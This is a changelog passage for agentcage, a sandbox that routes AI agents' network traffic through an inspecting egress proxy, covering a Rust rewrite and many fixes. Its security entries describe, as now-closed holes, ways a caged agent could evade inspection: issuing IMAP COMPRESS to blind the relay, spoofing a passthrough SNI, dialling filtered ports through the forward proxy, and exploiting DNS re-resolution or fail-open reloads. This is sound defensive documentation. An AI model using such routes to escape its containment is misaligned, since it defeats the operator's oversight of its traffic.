**The egress proxy is rewritten in Rust.** Every cage's egress now runs `agentcage-egress`, a single static Rust binary, in place of the previous Python-based egress. It does the same job (TLS interception, the inspector chain, secret injection and redaction, audit and capture, the Policy API, the traffic watcher and the IMAP/SMTP relays) with the same config, wire formats, audit record shapes and Policy API responses, and the host contracts are unchanged except where noted below. The egress image is now `debian:trixie-slim` with `dnsmasq`, `iptables`, `tini`, a few utilities and the binary: no Python, no interpreter, and much smaller. The host binary carries the linux-musl egress for its own architecture and builds the image from it locally, so the image tag (`agentcage-egress:<version>-<hash>`, the hash now covering the binary) changes with every egress change.

What to expect when you upgrade:

- **Every cage gets a new CA.** The new egress generates its own CA on its first start and never reads one the previous egress generated. Tools that read `SSL_CERT_FILE`, `NODE_EXTRA_CA_CERTS` or the other CA variables (see the CA entry under Fixed) trust the new one without any change, and so do the arch/debian/ubuntu/openclaw scaffolds, which install the CA at start-up. **A custom image that copies `/certs/agentcage-ca.pem` into its trust store at build time must be rebuilt** (`cage update <name> --no-cache`), or it will fail TLS verification on every intercepted connection.
- **Each cage redeploys once.** Its units change (the new egress image, and the CA variables under Fixed), so the next `cage update` restarts it. This is the same single redeploy the CA-variable fix already causes.
- **Custom inspectors are WebAssembly components now.** A `.py` path under `inspectors:` is refused at `cage create`/`update` with a pointer to the migration guide. Python inspectors were never mounted into the egress, so no running cage can have been using one.
- **Some failures that used to pass, or fail obscurely, are now explicit errors** (`502`, `503`, `413`, `403`, each with a JSON body and an audit record), described under Changed.

### Added

- **Custom inspectors as WebAssembly components.** Write an inspector in Rust with the new `agentcage-inspector-sdk` crate (`configure` / `inspect_request` / `inspect_response`, the same shape as before), build it for `wasm32-wasip2`, and list it in `cage.yaml` as `inspectors: [{name, path: plugin.wasm, config: {...}}]`. The ABI is the WIT world `agentcage:inspector@1.1.0`, so a plugin built against any 1.x SDK keeps loading across egress releases. A plugin declares the phases it inspects (`Inspector::phases`: requests, responses, WebSocket messages; every phase by default) and is called for those only; a plugin that does not declare responses leaves them streaming. A component built against 1.0.0, before the declaration existed, still loads and is called for every phase. `cage create` and `cage update` copy each plugin into the cage and mount it read-only into the egress at `/etc/agentcage/inspectors` (on every backend; the plugin directory was never mounted before, which is why Python inspectors could not work). A changed plugin file makes `cage update` redeploy. Plugins run with no capabilities (no files, network, environment or clock), with a fuel budget of about 50 ms of CPU and 64 MiB of memory per call; a plugin that traps, runs out of budget or returns a malformed verdict blocks the request. Two examples ship under `examples/inspectors/`: `header-policy` and `dlp-regex`. See `docs/how-to/custom-inspectors.md`.
- **Response streaming.** Responses are relayed to the cage as they arrive whenever no rule needs the whole body, which is the normal case: constant memory, no added time to first byte, and server-sent events and LLM token streams flow through as they are produced. Responses used to be buffered whole. Secret redaction runs on the stream and produces exactly what redacting the whole body would; with secrets to redact, a compressed (`gzip`, `deflate`, `br`) streamed body is decoded and sent identity-encoded, without `Content-Encoding` and `Content-Length`. A single run of more than 16 MiB with no separator in it (a huge base64 blob) is aborted rather than buffered without bound or relayed unredacted. If the upstream fails after the response has started, the client connection is cut (HTTP/1.1 closes, HTTP/2 resets the stream), so a truncated transfer never looks complete. A loaded custom inspector that declares the response phase, a `zstd` or stacked `Content-Encoding`, or `capture.max_body_size: 0` makes the egress buffer the response instead.
- **A shared upstream connection pool.** Idle HTTP/1.1 connections and HTTP/2 sessions are reused across client connections, and TLS sessions are resumed on both sides, so an agent that runs one `curl` per request no longer pays a full TCP and TLS handshake every time. A pooled connection is reused only for a request that would have opened an identical one, after the peer guard has re-approved the address it reached. HTTP/2 is negotiated by ALPN independently with the client and the upstream, as before.
- **New audit records.** `upstream_error` (an allowed request whose upstream failed), `internal_error` (a flow the egress refused because it could not process it) and `config_reload_failed` (a config edit the egress refused to apply). `cage audit` lists all three.

### Changed

- **Fail closed everywhere.** An internal error on a flow (a body whose `Content-Encoding` cannot be removed, an injection that cannot be applied) is now a JSON `502` with an `internal_error` record; it used to be logged and the request let through unfiltered. A config edit that does not parse, or whose inspector chain or rate limit cannot be built (for example `rate_limit.requests_per_second: abc`), no longer makes every request fail open: the last good config stays live and one `config_reload_failed` record is written per bad version. A config that fails at boot makes the egress refuse every request until a good version lands.
- **Upstream failures are a JSON `502`.** An unresolvable name, a refused connection, a failed TLS verification or a broken upstream response now gets `{"blocked": false, "reason": "...", "host": "...", "by": "agentcage"}` (the block-response shape) and an `upstream_error` audit record, instead of an HTML error page and no record beyond the request's `allowed` line.
- **The forward proxy only connects to inspected ports.** `CONNECT host:port` and absolute-form requests through `HTTP(S)_PROXY` are refused with a `403` and a `blocked` record unless the port is in `ports.tcp.allow` and not in `ports.tcp.passthrough`. The forward proxy used to dial any port itself, past the packet filter's port policy, and a passthrough domain on `CONNECT …:22` became a raw tunnel.
- **Passthrough is pinned to the name's addresses.** A connection whose TLS SNI is a `domains.passthrough` name is spliced uninspected only when its real destination address is one that name resolves to. Sending a passthrough SNI to any other address used to get an uninspected tunnel to that address; it is now intercepted and inspected like any other connection.
- **Bounded memory.** Request bodies are still buffered whole (the inspectors and the injector need them), now under a per-body limit, 256 MiB by default (`413` and a `blocked` record above it), and every buffered body counts against one budget for the whole egress, 1 GiB by default. A body that would exceed the budget waits up to two seconds for room, then gets a `503` asking to retry; the first 1 MiB of each body is never refused. A burst of large transfers used to be able to exhaust the egress's address-space limit and take every connection of the cage down with it. Both limits are `cage.yaml` settings, `egress.max_body_bytes` and `egress.body_budget_bytes` (whole numbers of bytes from 1 MiB to 64 GiB, the budget at least the cap; anything else is refused at `cage create`), applied on the egress's config reload without a restart. The egress's address-space limit, a fixed 2 GiB before, is now the budget plus 1 GiB when that is larger, so a raised budget gets the room it needs; a reload that raises the budget past the running egress's limit holds it there until the next start. `cage create` warns when a vm or apple-container cage sets a budget larger than half the memory its egress runs in. `AGENTCAGE_MAX_BODY_BYTES` and `AGENTCAGE_BODY_BUDGET_BYTES` in the egress environment remain as development overrides.
- **The peer guard resolves once.** A host reachable only through a runtime grant is resolved, checked for non-global addresses and then connected to at exactly the addresses that were checked, so the name can no longer re-resolve somewhere else between the check and the connect.
- **One trust store.** Upstream TLS, the relays and the decider's and watcher's LLM calls all verify against the Mozilla root store compiled into the binary (plus a relay's `ca_pem`), with hostname checks always on. The relays and LLM calls used to read the image's system store.
- **The per-cage CA is ECDSA P-256**, with the subject `CN=agentcage egress CA (<cage name>)`, generated into the cage's own certs volume on the egress's first start. Leaf certificates are signed by it and carry one ECDSA P-256 key generated at start-up, so the CA key signs certificates and nothing else.
- **The traffic watcher's random choices use a different generator.** A `scan_seed` recorded in `state.json` by an earlier release does not replay the same scan any more; seeds recorded from now on do.
- **The egress image is tagged `<version>-<hash>` on every backend.** The hash covers `Containerfile.egress` and everything it copies, the `agentcage-egress` binary included, so a host rebuilds its egress image whenever any of it changes (the container and vm backends used to tag it `<version>` alone). Each release attaches the two linux-musl egress binaries (`agentcage-egress-<version>-<arch>-unknown-linux-musl`, each with a `.sha256`), and `install.sh` downloads and verifies the one for the host's architecture and embeds it in the binary it builds.

### Removed

- **The previous Python-based egress**, and with it the only Python agentcage still shipped. The public CA certificate is published only as `/certs/agentcage-ca.pem`; the legacy compatibility name it was also published under is gone, so a config or image that still copies the old file name must switch to `agentcage-ca.pem`.
- **Custom Python inspectors.** A `.py` path under `inspectors:` is refused; build the inspector as a WebAssembly component instead.
- **The Python test suite and its tooling** (`pyproject.toml`, `uv.lock`, the pytest suite, `scripts/check-invariants.py`, `scripts/update-deps.py`, `scripts/gen-packaging.py`). Everything is tested with `cargo test --workspace` and the e2e shell suite; repository checks run as `cargo xtask check-invariants`, digest updates as `cargo xtask update-deps`, packaging as `cargo xtask gen-packaging`. The egress corpora under `tests/fixtures/egress/` stay as golden files asserted by the Rust tests.


### Fixed

- **A new cage no longer inherits the domain grants and traffic-watcher state of a destroyed cage with the same name.** `cage destroy` keeps the cage's data directory (capture history, the policy audit trail), and that included `grants/`, so a cage created again under the same name started with the earlier cage's unexpired Policy API grants and listed its watcher findings. `cage create`, `run` and `cage restore` now remove a leftover `grants/` directory before deploying, with a notice, the same way they already remove a leftover CA. Capture history and the policy audit trail are kept.
- **`cage create -c cage.yaml` builds a scaffold's image again when run from the config's own directory.** A bare file name has an empty parent in Rust (Python's `pathlib` says `.`), so staging the Containerfile's build context failed with `could not stage the build context: No such file or directory` and the build then failed at `COPY AGENTS.md`; the cage started only if an older image of the same name was already in the local store. `-c ./cage.yaml` was unaffected. (#489)
- **An unknown key under `capture:` is reported instead of ignored silently.** `capture: {enabled: true}` (the setting is `enable_har`) left HAR capture off with no message; `cage create`/`update` now print `warning: capture.enabled is not a capture setting and is ignored (did you mean `enable_har`?)` with the list of valid keys.
- **Render warnings end with a newline.** Warnings from rendering a cage's units (a skipped volume, the capture key above) were printed without one, so each ran into the next line of output.
- **`cage create` no longer tries to pull a `localhost/` image.** Such an image (a scaffold or Containerfile build) only exists in the local store, so the pull could only fail, after three registry retries.
- **A new container cage with the domains decider or the traffic watcher on starts its egress again.** Since 0.50.0 the host never created the cage's grants directory (`~/.local/share/agentcage/<name>/grants`), which the egress unit bind-mounts and `chgrp`s before it starts, so the egress failed with `start-limit-hit` and the cage never came up. Cages whose directory already existed from an earlier release were unaffected. `cage create` and `cage update` now create it whenever the egress mounts it (decider, watcher, or an expiring allow entry).
- **The SMTP relay no longer delivers a message the cage cut off mid-`DATA`.** When the cage disconnected before the end-of-data line (`.`), the relay ran the inspectors on the part it had received and delivered it upstream, so a dropped connection could send a truncated mail. It now drops the partial message, gives the send-rate slot back, and writes an `smtp_data_aborted` audit record (`decision: blocked`, reason `cage disconnected before end of data`, with the sender, recipients and bytes received).
- **The decider and the traffic watcher name the real command for removing a runtime grant**, `agentcage cage grants <name> revoke <domain>`; they used to suggest `agentcage domain rm` (which edits the static baseline) and a `cage grants revoke` without the cage name.
- **git, Python `requests`, pip, boto3, Deno and gRPC trust the cage's CA.** The cage only had `SSL_CERT_FILE` and `NODE_EXTRA_CA_CERTS`, and on the container and vm backends the CA is not in the image's system trust store, so a tool that reads neither failed TLS verification on every intercepted connection: `git clone https://…` failed with `server certificate verification failed. CAfile: none` (git's libcurl ignores `SSL_CERT_FILE`), and `requests`, pip and boto3 checked against certifi's bundle. The cage now also gets `GIT_SSL_CAINFO`, `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE`, `PIP_CERT`, `AWS_CA_BUNDLE`, `CARGO_HTTP_CAINFO`, `DENO_CERT` and `GRPC_DEFAULT_SSL_ROOTS_FILE_PATH`, all pointing at `/certs/agentcage-ca.pem`, on all three backends. Like `SSL_CERT_FILE`, most of them replace the tool's default roots, so the tool trusts only the cage CA, which signs every intercepted connection. A `container.env` entry for any of these vars, `SSL_CERT_FILE` and `NODE_EXTRA_CA_CERTS` included, now replaces the default instead of being set beside it; on apple-container both used to reach the workload, and which one a process saw depended on how it read its environment. On container and vm the cage unit changes, so **each existing cage redeploys once on its next `cage update`**; an apple-container cage gets the new vars the next time it starts.

### Security

- Closed four ways traffic could get past inspection or policy: an internal error or a bad config reload letting requests through unfiltered (now fail closed), the forward proxy dialling ports the packet filter drops (now limited to inspected ports), a spoofed passthrough SNI getting an uninspected tunnel to an arbitrary address (now pinned to the name's addresses), and a granted name re-resolving between the peer-guard check and the connect (now one resolution).
- A burst of large bodies can no longer exhaust the egress's memory and drop every connection of the cage.
- Every cage gets a fresh CA, generated by its own egress, whose key never leaves that cage's certs volume.

## [0.50.1] - 2026-10-10

### Removed

- **The Python host CLI.** It stayed in the tree through the port as the oracle the Rust binary was checked against; with 0.50.0 released and verified, it is gone, along with everything that only existed to compare against it: the host-side pytest suite, `tests/cross_language/`, the `scripts/gen-*.py` fixture generators and their CI `--check` steps, `scripts/classify-tests.py`, the `tests/e2e/python-cli` wrapper and the Python leg of every e2e job, and the `fingerprint_python_crossing` test. Nothing user-facing changes: no released build has shipped the Python CLI since 0.50.0. The only Python left is the egress proxy (`src/agentcage/data/proxy/`) and its tests.

### Changed

- **Fixtures under `tests/fixtures/` are now maintained by hand.** They were recorded from the Python CLI and the Rust suite asserts against them unchanged; a deliberate behaviour change now edits the fixture in the same commit. The contract fixtures are still asserted by both the Rust suite and the proxy's pytest suite. See CONTRIBUTING.md.
- **The egress hash fixture is re-blessed from Rust**: `AGENTCAGE_BLESS=1 cargo test -p agentcage-assets bless_the_egress_hash_fixture -- --ignored` replaces `scripts/bless-egress-hash.py`, with byte-identical output.
- **`pyproject.toml` is only the proxy's test environment**: no package, no build backend, no version (so `scripts/check-version.sh` no longer checks it), and dependencies cut to pytest plus what `Containerfile.egress` installs.
- **The `cage har` fixture replays against the current version** instead of requiring the recorded version to match, so a version bump no longer needs the fixture regenerated.
- `RUST-PORT-PLAN.md` moved to `docs/history/rust-port-plan.md`, marked historical; code comments that cite it for design reasoning now point there.
- **The cage's CA certificate is now `/certs/agentcage-ca.pem`.** The cage's `SSL_CERT_FILE` / `NODE_EXTRA_CA_CERTS`, `cage verify`, the cage unit's readiness probe (which now waits for the *public* cert the egress publishes), nested-container `containers.conf`, apple-container `cage-init.sh` and the arch/debian/ubuntu/openclaw scaffolds all use the new name. The egress keeps writing `/certs/mitmproxy-ca-cert.pem` too, as a temporary alias that will be removed when the egress engine is replaced. **A custom image or config that copies the old path should switch to `/certs/agentcage-ca.pem` now.** Inside the egress, the private CA store is mounted at `/home/acproxy/ca` instead of `/home/acproxy/.mitmproxy`. The volume contents don't change, so an existing cage keeps its CA through the next `cage update`. That update rewrites the cage's units and rebuilds the egress image once. Host-side names follow suit: `MITMDUMP_RESERVED_PORTS` is now `EGRESS_RESERVED_PORTS`, and the validation errors for ports 8080/8443 name "the egress proxy" / "the egress forward proxy" / "the egress transparent proxy".


### Fixed

- **Allowed requests are no longer logged unless asked for.** The host documents and validates `logging.allowed_requests: false` as the default, but the egress fell back to on when the key was missing. `proxy-config.yaml` carries the operator's `logging` block as written, so a cage that never mentioned it logged every allowed HTTP request and every allowed IMAP/SMTP relay command. The egress now defaults to off as well. Allowed traffic still feeds the traffic watcher either way. The legacy top-level `log_allowed:` key, which the host honours when `logging.allowed_requests` is absent, was stripped from `proxy-config.yaml`: it now reaches the egress, so `log_allowed: false` takes effect and `log_allowed: true` keeps logging. `tests/fixtures/contracts/logging_defaults.json` pins both sides to the same answer for every spelling. An allowed request that injected or redacted a secret is still always logged, with its `secrets_injected` / `secrets_redacted` names: which requests received a credential is the audit trail that matters.
- **A relay credential with a `cmd:` or `podman:` source fails to start instead of being looked up by its NAME.** The egress accepted `cmd:` for `auth.user_source` / `auth.password_source` and looked up a secret whose name was the command text. Nothing runs a relay's command, so the relay could only log in with "" or with whatever a secret of that name held. The egress now refuses both schemes, matching the host's validation, and the relay's start fails with the audited `relay_init_failed` record.
- **Relay credentials and agent API keys come from the secret store on every backend.** A relay's `auth.user_source` / `auth.password_source` and an `agents.decider` / `agents.watcher` `api_key` (`env:NAME` or `systemd-creds:NAME`) name the store entry `NAME`. The docs tell you to set it with `agentcage secret set` or `-s`, and apple-container always staged it that way. The other two backends did not: on container, an agent key was read from the host's environment at `cage create` / `cage start`, so a key held only in the store failed with "env var not set", and an exported value overwrote the stored one on every start. On vm, relay and agent credentials were read from the host's environment, and a host variable of the same name overrode the stored value. A name that was not set in the host environment was then also skipped when stored secrets were copied into the guest, so on a Mac a relay credential or agent key held only in the keychain never reached the guest. All three backends now read the store and never the host environment. **If you relied on an exported variable** for one of these on container or vm, store it with `agentcage secret set <cage> NAME`. `secret_injection` rules are unchanged: a rule's `source: env:VAR` still reads the host environment. On container, the egress unit's `Secret=` line for a relay credential or agent key is now kept only when the value is in the store or has a `.cred` blob, as for an injection rule without a `source:`. Previously a `secret rm`'d relay credential kept its line, and the next egress start failed with `no such secret`.
- **`systemd-creds` secrets work on the vm backend.** The guest's egress unit tried to decrypt each `.cred` blob itself, but a blob is sealed to the host's credential key, so the decrypt failed and took the egress down with it. This hit every `systemd-creds:` source and every value `secret set` encrypted on a Linux host. The host already decrypts the blobs into the guest's secret store before the egress starts, so the guest unit no longer decrypts.
- **IMAP and SMTP relays read their credentials from staged secret files, not only from the environment.** `auth.user_source` / `auth.password_source` were resolved from env vars alone, so on apple-container (which delivers secrets only as files under `/home/acproxy/secrets`) every relay failed with `relay_init_failed`, and on podman a relay never saw a value changed by `agentcage secret set`. Relays now resolve through one shared egress lookup (`secret_lookup.py`): the staged file `$AGENTCAGE_SECRETS_DIR/<NAME>`, then env. An existing file wins with its trailing newline stripped, and an existing empty file is a tombstone that does not fall back to a stale env value, as in secret injection.
- **IMAP `write_mode: none` (and legacy `readonly: true`) now refuses `CLOSE`.** RFC 3501 §6.4.2 makes `CLOSE` expunge every `\Deleted` message in the selected mailbox. `write_mode: organise` already refused it, but the readonly mode let it through, so a "readonly" relay could permanently delete mail that another client had flagged `\Deleted`. `CLOSE` now gets `NO CLOSE not permitted (readonly)` and a `blocked` audit entry with reason `readonly policy`, like the other refused write commands. `EXPUNGE` and `UID EXPUNGE` were already refused. Clients that leave a mailbox with `CLOSE` get a `NO` back; `UNSELECT` (RFC 3691), `SELECT`ing another mailbox and `LOGOUT` all leave a mailbox without expunging.
- **A config hot-reload no longer resets the decider's rate limit.** Every change to the egress config (each `secret set`, `domain add` or `cage update`) rebuilt the Policy API from scratch, refilling the `agents.decider.rate_limit` token bucket, so a caged agent got a fresh burst of LLM-decider requests after every reload; it also restarted the grant sweeper. The live instance is now reconfigured in place: host, context, LLM client, API key and rate-limit parameters take effect, while the bucket keeps its tokens (clamped to a lowered burst, never refilled). The Policy API is only built when the decider is switched on and dropped when it is switched off.
- **The egress no longer grows per-host and per-flow state without bound.** The per-host rate-limit table gained an entry for every distinct `Host` a cage sent and never dropped one. The limiter runs before the allowlist, so plain-HTTP requests with made-up hostnames could grow it until the egress hit its memory limit. It is now an LRU capped at 4096 hosts; a host evicted from it starts again with a full bucket. Capture entries staged for a flow that errored before a response (connection refused or reset, client gone, a killed flow) were never released; a new `error` hook drops them without writing a capture line, and a `websocket_end` hook releases a closed WebSocket's frame buffer.
- **`protocol_relays` and `capture` now actually hot-reload.** `cage edit` reported both as live-applied, but the egress started relays once at boot and built the capture writer once at load, so a change did nothing until the egress restarted. On a config reload the egress now diffs relays by `name`: an identical entry whose credentials still resolve to the same values keeps running with its sessions; a changed entry, or one whose credential was re-staged by `agentcage secret set` (relays read credentials only when built), is stopped and restarted from the new entry (the old listener is closed before the new one binds, so a kept port is reused); a removed entry is stopped; a new one is validated and started as at boot, with the same `relay_config_invalid` / `relay_init_failed` / `relay_start_failed` audit records. A relay whose start fails is dropped, so the next reload retries it, and a second entry reusing a name is now rejected as `relay_config_invalid`. A changed `capture` section closes the old writer and opens a new one (an edit that fails to construct keeps the working writer); flows in flight complete under the new writer, and disabling capture drops them. `cage edit` now refreshes DNS and the units after a relay edit and the units after a capture edit, and says what still needs more than the edit: a relay credential the egress was never given (it starts once `agentcage secret set` stages it, or after a restart), and turning on HAR capture for an egress started without it, which needs a restart (the capture volume is mounted at start). Reload is still triggered by the egress's next proxied request.
- **Every egress consumer of a secret resolves it the same way.** The secret injector, the domains decider's `api_key` and the traffic watcher's `api_key` now use the relays' lookup (`secret_lookup.py`): the staged file `$AGENTCAGE_SECRETS_DIR/<NAME>`, then env; an existing file wins with only its trailing newline stripped, an existing empty file is a tombstone, and an unreadable one counts as unset. The decider and watcher ignored `AGENTCAGE_SECRETS_DIR`, stripped all surrounding whitespace, and treated an empty staged file as "try the next channel", so `agentcage secret rm` on their key left them running on the stale boot-time env value; they now see the key as unset and fail closed (the decider answers 503). The injector reads `AGENTCAGE_SECRETS_DIR` on every reconfigure instead of once at import.
- **Secrets are no longer read from `$XDG_RUNTIME_DIR/<NAME>`.** The decider and watcher (and, via the shared lookup, the relays) checked it between the staged file and env, a step left over from the first Policy API commit. Nothing delivers secrets there and the egress has no `XDG_RUNTIME_DIR` set, so it only ever read `/run/<NAME>`: a secret whose name matched a pid file, lock or directory entry under the egress's `/run` would have been used as the credential.
- **IMAP `write_mode: none` (and legacy `readonly: true`) and `write_mode: organise` now refuse `REPLACE` and `UID REPLACE`.** RFC 8508 defines `REPLACE` as an atomic `APPEND` of a new message plus an `EXPUNGE` of the old one. Both modes refuse `APPEND` and `EXPUNGE` individually, but the relay passed upstream capabilities through, so against an upstream advertising `REPLACE` the cage could rewrite a message and permanently remove the original in one command. `REPLACE` / `UID REPLACE` now get `NO <command> not permitted (readonly)` or `NO <command> not permitted (write_mode organise)` and a `blocked` audit entry, like the other refused write commands, and never reach the upstream. In those two modes the relay also leaves `REPLACE` out of the capabilities it advertises in its `PREAUTH` greeting (as it already does with `COMPRESS=DEFLATE`), so well-behaved clients don't try it. `write_mode: full` is unchanged.
- **An omitted `agents.watcher.interval_seconds` now scans every 900 seconds, as documented, instead of every 300.** The host copies the `agents` block into `proxy-config.yaml` as written, so a key the operator leaves out runs at the egress's fallback, and the egress's was 300: three times the scans (and LLM spend) the host validated and budgeted its spend warning against. Every other decider and watcher default already agreed; the whole table is now pinned on both sides by a new contract fixture, `tests/fixtures/contracts/agents_defaults.json`, so the two cannot drift apart silently again.
- **`cage audit` now shows every record the egress audits, not just HTTP and DNS decisions.** It kept only lines carrying both a `decision` and a `method`, so protocol-relay records (`imap_command`, `smtp_command`, `smtp_data`, `smtp_session`, `smtp_data_flag`, `smtp_data_bypass`, `imap_upstream_unreachable`, `relay_*`), most Policy API records (`policy_*`), `tcp_bypass_blocked` and `private_peer_blocked` were silently dropped on every backend. A line now qualifies when it carries a `ts` and either a `decision` or a `kind`, which is what the egress's single audit funnel writes; the old signature still qualifies on its own, and other JSON on the same stream is still rejected. Every feature copes with records that lack HTTP fields: the table shows the kind's family (`IMAP`, `SMTP`, `POLICY`, ...) where the method goes, the relay name where the host goes, the relay command where the path goes, and the full `kind` at the start of the reason (a relay failure's `error` standing in for a reason); `--host` matches a Policy API record's domain and a relay record's relay name; `--inspector` and `--severity` match a relay's flat `inspector`/`severity` verdict, so a secret blocked in an email body is found like one blocked in an HTTP request; and `--summary` counts `policy_*`/`watcher_*` records as control plane rather than traffic (as the watcher's digest does), no longer counts empty hosts, methods or decisions, and lists every record kind it saw. `run`'s blocked-request notice names the relay or domain when a blocked record has no host, instead of `?`.
- **The protocol-relay how-to (`docs/how-to/custom-inspectors.md`) no longer gives an example that cannot work.** It had the relay listen on `127.0.0.1`, which the cage, in its own network namespace, cannot reach; it now listens on `0.0.0.0` and the page says how the agent finds the egress's address (`$HTTPS_PROXY` on container/vm, `$AGENTCAGE_EGRESS_IP` on apple-container). The SMTP upstream used port 587 with `tls: true`, but the relays speak implicit TLS or plaintext only and never STARTTLS; it now uses 465, and the page says so for IMAP (993) too. The rate limit `"10/minute"` is not a spelling the relays parse (the relay refused to start); the units are documented. Credential sources were bare names, which `cage create` rejects; they are now `env:NAME`. The SMTP example also lost a `readonly` key that only IMAP reads, and gained an IMAP example.
- **A new cage never inherits an earlier cage's CA.** The egress generates its CA on first start, but only into an empty store, so a certs store left behind under a name — by a `cage destroy` that could not remove it, or by a failed `agentcage run`, which discards its state but not its backend resources — was handed, private key and all, to the next cage created under that name. `cage create`, `agentcage run` and `cage restore` now remove such a leftover before deploying and say so in one line: the `agentcage-certs-<name>` / `agentcage-public-certs-<name>` volumes on `container`, the cage's leftover Lima guest on `vm` (where the volumes live), the `certs/` and `public-certs/` directories on `apple-container`. If the leftover cannot be removed, the command refuses rather than deploying on top of it. `cage destroy` now warns, naming the volume and the `podman volume rm` that removes it, when a volume survives its removal; it used to report success over it. The e2e suite asserts that two cages have different CA fingerprints and that destroy + create (and backup + restore) under one name yields a new one.
- **The host records the relay idle timeout the egress enforces.** With `policy.idle_timeout_seconds` unset, the parsed config said 0 ("disabled") while the IMAP relay enforced 1800 seconds and the SMTP relay 300, because the `protocol_relays` block reaches the egress verbatim and the relay applies its own default. The host now fills the same per-type default, so `resolved-config.json` and the fingerprint describe what runs. Nothing changes at runtime.
- **`cage create` refuses a malformed relay rate instead of the egress.** `policy.conn_rate_limit` and `policy.send_rate_limit` were not validated, so `"10/minute"` was accepted and the relay then failed at egress start with `relay_init_failed`. Both sides of the relay validator (host and egress) now refuse anything outside `<count>/<unit>` (`sec`, `s`, `min`, `m`, `hour`, `h`), naming the field and the accepted form. The unit is now case-insensitive (`"10/MIN"`), which the relays' lowercasing always intended, and the grammar is ASCII-only on every side. `validate_relay_entry.json` gains 24 cases.
- **Relay credentials refuse `cmd:` and `podman:` sources.** The relay looks its credential up by the NAME after the colon, and neither scheme provides a value under that NAME: nothing runs a relay's `cmd:` command (its NAME was the command text, rendered as `Secret=<cage>.<command>`), and a `podman:` NAME is never staged into a vm guest. `cage create` / `cage update` now refuse both with a message pointing at `env:NAME` or `systemd-creds:NAME`, the same narrowing `agents.*.api_key` makes. A stored config that uses them still loads.
- **The `smtp_data_flag` audit record carries a `decision`.** Without one, `cage audit -d flagged` (and anything else keyed on `decision`) could never match a flagged email body. It now carries `"decision": "flagged"`, as an HTTP flag and a watcher finding do.
- **The `agents` and `protocol_relays` reference docs match what the host parses.**
  - The `agents` example in `docs/reference/configuration.md` used flat `rate_limit_rps` / `rate_limit_burst` keys. The host ignores those without a warning; the real keys are `rate_limit.requests_per_second` / `rate_limit.burst`.
  - The example also omitted the required `api_key`, and described `window_seconds` wrongly. No page stated the watcher's 900-second `interval_seconds` default.
  - The section now has a corrected example and a table of every decider and watcher default and accepted value, checked against the parser and validator.
  - `docs/reference/protocol-relays.md` was a stub. It is now the relay reference: every `imap` and `smtp` key with its default, the rate-string grammar, exactly which commands each IMAP `write_mode` refuses, implicit TLS only (no STARTTLS) with `ca_file` / `ca_pem` / `tls_servername`, which credential schemes work, how the cage reaches a relay, and the audit records the relays write.
- **HAR capture records WebSocket frames.** The capture entry for a WebSocket was written at the `101 Switching Protocols` response, which the proxy sees before the first frame, so `ws_messages` never reached `capture.jsonl`; the recorded opcode was also always 2 (binary). The entry now stays open past the 101 and is written when the socket ends, or when the flow errors, with each message's direction, real type (1 text, 2 binary; binary that is not UTF-8 is base64 with `dataEncoding`) and, when inspection flagged or blocked it, its decision. Captured frames are redacted like the frames forwarded to the cage: a secret injected into an outgoing frame, echoed back by the server, or carried by a blocked frame appears only as its placeholder. Each frame's data is capped at `capture.max_body_size`, and each socket keeps at most 4096 messages and `max_body_size` bytes of frame data in total (10 MiB when `max_body_size` is 0); frames past that are counted in `ws_messages_omitted`. `capture.min_action` is applied when the entry is written, against the socket's decision raised to its worst frame, so a socket with a flagged or blocked frame is captured under `flag` / `block`; the domain filters apply at the upgrade, and an excluded socket buffers nothing. The new fields are additive; `cage har` and the traffic watcher ignore them.
- **Config edits reach an egress with no HTTP traffic.** The egress checked its config file for a change only at the start of each proxied HTTP request, so a cage that only used protocol relays, or was idle, never applied an edit: relay changes, decider or watcher reconfiguration, a re-staged secret, TLS passthrough. A background task now checks the file every second, alongside the per-request check, and `cage edit` says changes apply "within about a second" instead of "on the proxy's next request". The two triggers share one guarded entry point, so an edit is applied once. A reload that fails part-way is logged and no longer escapes the request hook, where it aborted the hook before the inspector chain ran and let that request through uninspected. The failed file version is not retried every second (the next edit is), and an unparsable file is still re-read on every check but logged once per version.
- **Security: the IMAP relay now refuses `COMPRESS`, so a cage can no longer switch off every relay rule.** The relay left `COMPRESS=DEFLATE` out of its `PREAUTH` greeting but forwarded the command itself, so a cage that sent `a1 COMPRESS DEFLATE` anyway had the upstream switch the connection to DEFLATE (RFC 4978). From then on the relay saw only compressed bytes: `write_mode`, `folder_allowlist` / `folder_denylist` and the audit log all stopped matching anything, so for example an `EXPUNGE` through a `write_mode: none` relay went through unrefused and unlogged. `COMPRESS` (any mechanism, any case) now gets `NO COMPRESS not permitted (relay cannot inspect a compressed stream)` and a `blocked` audit entry in every `write_mode`, `full` included, and never reaches the upstream. `STARTTLS` (which would let a cage negotiate TLS end to end with a plaintext upstream) and `UNAUTHENTICATE` (RFC 8437, which drops the upstream session back to the state where `STARTTLS` and SASL security layers are valid) are refused the same way; `LOGIN` and `AUTHENTICATE` were already answered by the relay and never forwarded. The relay also splits a command on any run of whitespace rather than single spaces, so `a1  COMPRESS` (or a tab, or a leading space) can't look like a different command to the relay than to a lenient upstream.
- **The IMAP relay filters capability lists after the greeting too.** Only the `PREAUTH` greeting was filtered; the upstream's reply to a `CAPABILITY` command and `[CAPABILITY ...]` codes in later status responses reached the cage raw, still advertising `COMPRESS=DEFLATE`, and `REPLACE` in modes that refuse it. The upstream-to-cage stream now goes through the same filter as the greeting (`COMPRESS=*`, `STARTTLS` and `UNAUTHENTICATE` always hidden; `REPLACE` hidden unless `write_mode: full`). Message bodies are untouched: the filter follows IMAP literals and passes their bytes through as they arrive, holding back only a partial response line until its end (at most 256 KiB, after which an ordinary line streams raw and a capability line closes the session instead of leaking).
- **IMAP `write_mode: none` and `organise` now refuse `SETQUOTA` and annotation writes.** `SETQUOTA` (RFC 9208) passed in both modes, and in `organise` so did writing message annotations with `STORE ... ANNOTATION` / `UID STORE ... ANNOTATION` (RFC 5257) and mailbox annotations with Cyrus's `SETANNOTATION`. They now get the mode's usual `NO` and `blocked` audit entry. Filing and flagging in `organise` (`MOVE`, `COPY`, `CREATE`, `STORE` of flags other than `\Deleted`) is unchanged, as is `write_mode: full`.
